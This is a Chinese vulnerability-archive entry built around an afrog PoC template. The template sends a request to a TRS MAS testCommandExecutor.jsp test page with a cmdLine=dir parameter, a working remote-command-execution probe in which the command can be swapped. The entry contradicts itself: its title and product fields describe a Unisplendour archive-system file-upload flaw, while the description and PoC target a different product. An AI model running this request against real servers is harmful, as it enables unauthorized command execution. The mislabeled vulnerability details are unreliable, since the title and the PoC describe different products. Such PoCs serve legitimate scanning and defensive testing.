---
title: 'max-test-command-executor-rce: 紫光档案管理系统 upload.html 后台文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 紫光
product: 紫光档案管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/max-test-command-executor-rce.yaml
biupoc_url: https://poc.biu.life/ti/UaGaUIFuN0gt7cULG1Dya1r66fnDmMG0srZ8TY4PDvGVmJrDO6E1RO04SoqTVrYUNVMOetmCxAbuV0yTGVj8XZVafmTrr5_98SzusovnT60soCSNiuhXpWNaJfYjkwNDoys7s_tKTWNYXSX4Go5fcTvLv1sgv0g
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-upload.html-%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17713330.html
- https://cn-sec.com/archives/2048247.html
- https://wiki.timlzh.com/PeiQi-Wiki/wiki/webapp/%E7%B4%AB%E5%85%89%E8%BD%AF%E4%BB%B6/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20upload.html%20%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_33530840/article/details/140021862
- https://ddpoc.com/DVB-2024-7985.html
---

# max-test-command-executor-rce: 紫光档案管理系统 upload.html 后台文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UaGaUIFuN0gt7cULG1Dya1r66fnDmMG0srZ8TY4PDvGVmJrDO6E1RO04SoqTVrYUNVMOetmCxAbuV0yTGVj8XZVafmTrr5_98SzusovnT60soCSNiuhXpWNaJfYjkwNDoys7s_tKTWNYXSX4Go5fcTvLv1sgv0g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：紫光档案管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

拓尔思 MAS testCommandExecutor.jsp测试文件存在远程命令执行漏洞，当网站运维者未删除测试文件时，攻击者通过漏洞可以获取服务器权限fofa: "MAS媒资管理系统登录页面"

## PoC

```yaml
id: max-test-command-executor-rce

info:
  name: 紫光档案管理系统 upload.html 后台文件上传漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    拓尔思 MAS testCommandExecutor.jsp测试文件存在远程命令执行漏洞，当网站运维者未删除测试文件时，攻击者通过漏洞可以获取服务器权限
    fofa: "MAS媒资管理系统登录页面"
  tags: max,command-executor,rce
  created: 2025/03/19

rules:
  r0:
    request:
      method: GET
      path: /mas/front/vod/main.do?method=newList&view=forward:/sysinfo/testCommandExecutor.jsp&cmdLine=dir&workDir=&pathEnv=&libPathEnv=
    expression: response.status == 200 && response.body.ibcontains(b'D:\\TRS\\TRSMAS\\')
expression: r0()
```

独立文件：[`pocs/2025/2025_max-test-command-executor-rce-紫光档案管理系统-upload-html-后台文件上传漏洞.yaml`](../../pocs/2025/2025_max-test-command-executor-rce-紫光档案管理系统-upload-html-后台文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/max-test-command-executor-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-upload.html-%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17713330.html
- https://cn-sec.com/archives/2048247.html
- https://wiki.timlzh.com/PeiQi-Wiki/wiki/webapp/%E7%B4%AB%E5%85%89%E8%BD%AF%E4%BB%B6/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20upload.html%20%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_33530840/article/details/140021862
- https://ddpoc.com/DVB-2024-7985.html
